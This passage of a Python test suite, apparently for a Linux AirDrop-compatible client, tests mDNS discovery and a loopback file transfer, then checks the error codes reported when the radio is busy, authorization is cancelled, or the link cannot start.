    subprocess.run(ns + [setup + 'exec "$@"', "mdns", sys.executable, "-c", run, str(Path(__file__).parent), str(tmp_path), shape, cadence, flags],
                   check=True, timeout=70)


def _mdns_transfer(tmp, shape, cadence, flags):
    import struct
    env = _scripted_link(tmp, [{"state": "up", "api": 11, "mode": "shared", "channel": 149, "iface": "lo"}])
    env.update(DBUS_SYSTEM_BUS_ADDRESS=f"unix:path={tmp}/no-bus", AIRDROP_TXT_FLAGS=flags,
               AIRDROP_MDNS_SHAPE=shape, AIRDROP_MDNS_CADENCE=cadence)
    rhome, shome = tmp / "rx", tmp / "tx"
    rhome.mkdir()
    shome.mkdir()
    note = tmp / "note.txt"
    note.write_text("via mDNS")
    rx = JsonCli(rhome, CLI, "receive", "--no-ble-scan", "--iface", "lo", "--port", "0", "--ask",
                 "--name", "Linux Box", "--dump", str(rhome / "dump"), env=env)
    try:
        port = rx.wait("visible")["port"]
        # This socket never joins the group. An unsolicited announcement
        # cannot satisfy the query or mask a multicast-only implementation.
        with socket.socket(socket.AF_INET6, socket.SOCK_DGRAM) as udp:
            idx = socket.if_nametoindex("lo")
            udp.settimeout(3)
            udp.bind(("fe80::1234", 5353, 0, idx))
            question = b"\x08_airdrop\x04_tcp\x05local\0" + struct.pack("!HH", 12, 0x8001)
            udp.sendto(struct.pack("!6H", 0, 0, 1, 0, 0, 0) + question, ("ff02::fb", 5353, 0, idx))
            packet, source = udp.recvfrom(1500)
            answers, extra = {"": (1, 5), "v1": (1, 3), "zeroconf": (5, 0)}[shape]
            assert source[1] == 5353 and struct.unpack("!6H", packet[:12]) == (0, 0x8400, 0, answers, 0, extra)
        tx = JsonCli(shome, SENDER_CLI, "send", "--iface", "lo", "--dump", str(shome / "dump"), env=env)
        try:
            peer = tx.wait("peer")
            assert peer["name"] == "Linux Box" and peer["available"]
            mdns = json.loads(next(shome.glob("dump/*/*-mdns.json")).read_text())
            assert mdns["host"] == peer["id"] == "fe80::1234%lo" and mdns["port"] == port
            discover = json.loads(next(rhome.glob("dump/*/*-Discover.json")).read_text())
            expected = int(flags, 0) if flags else RECEIVER_FLAGS
            assert int(mdns["txt"]["flags"]) == discover["plist"]["DeviceSupportFlags"] == expected
            tx.send(pick=peer["id"], paths=[str(note)])
            ask = rx.wait("ask", asking=True)
            rx.send(answer="accept", id=ask["id"])
            rx.wait("answered", by="user", decision="accept")
            rx.wait("transfer", phase="done", id=ask["id"])
            tx.wait("transfer", phase="done")
            assert (rx.downloads / note.name).read_bytes() == note.read_bytes()
        finally:
            tx.close()
    finally:
        rx.close()
    for cli in (rx, tx):
        assert not cli.bad and not cli.seen("error")
        assert [e["phase"] for e in cli.seen("session")] == ["starting", "up", "down"]


def _find_with_link(home: Path, env: dict) -> tuple[int, dict, str]:
    cli = JsonCli(home, CLI, "find", "-t", "1", env=env)
    error = cli.wait("error", timeout=15)  # stdin stays open: its end means "stop" to a --json command
    code = cli.proc.wait(timeout=15)
    return code, error, cli.proc.stderr.read()


def test_shell_hears_busy_when_another_session_holds_the_radio(homes, tmp_path):
    env = _scripted_link(tmp_path, [{"state": "error", "code": "busy",
                                     "message": "another AirDrop session is running (stop it first)"}])
    code, error, err = _find_with_link(homes[0], env)
    assert code == 1 and error["code"] == "busy" and "another AirDrop session" in err


def test_shell_hears_busy_from_a_helper_that_says_so_only_in_words(homes, tmp_path):
    env = _scripted_link(tmp_path, [{"state": "error", "message": "another AirDrop session is running (stop it first)"}])
    code, error, _ = _find_with_link(homes[0], env)
    assert code == 1 and error["code"] == "busy"


def test_shell_hears_auth_when_the_password_prompt_is_cancelled(homes, tmp_path):
    env = _scripted_link(tmp_path, [], pkexec_exit=126)
    code, error, _ = _find_with_link(homes[0], env)
    assert code == 1 and error["code"] == "auth"


def test_shell_hears_link_when_the_radio_cannot_start(homes, tmp_path):
    env = _scripted_link(tmp_path, [{"state": "notice", "message": "Wi-Fi 'Home' is paused"},
                                    {"state": "error", "message": "channel 149 is No-IR in the current regulatory domain"}])
    code, error, err = _find_with_link(homes[0], env)
    assert code == 1 and error["code"] == "link" and "No-IR" in error["message"] and "Wi-Fi 'Home' is paused" in err
